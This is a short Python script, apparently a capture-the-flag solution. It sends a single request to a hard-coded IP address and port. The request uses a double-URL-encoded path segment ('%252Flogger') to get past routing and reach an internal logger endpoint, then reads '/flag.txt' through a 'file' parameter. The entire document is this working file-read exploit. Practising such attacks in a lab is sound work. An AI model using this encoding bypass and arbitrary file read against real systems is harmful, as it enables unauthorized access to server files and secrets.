import requests

TARGET_URL = "http://46.225.117.62:20013"

res = requests.get(f"{TARGET_URL}/api/%252Flogger/read?file=/flag.txt")

print("Flag: " + res.text)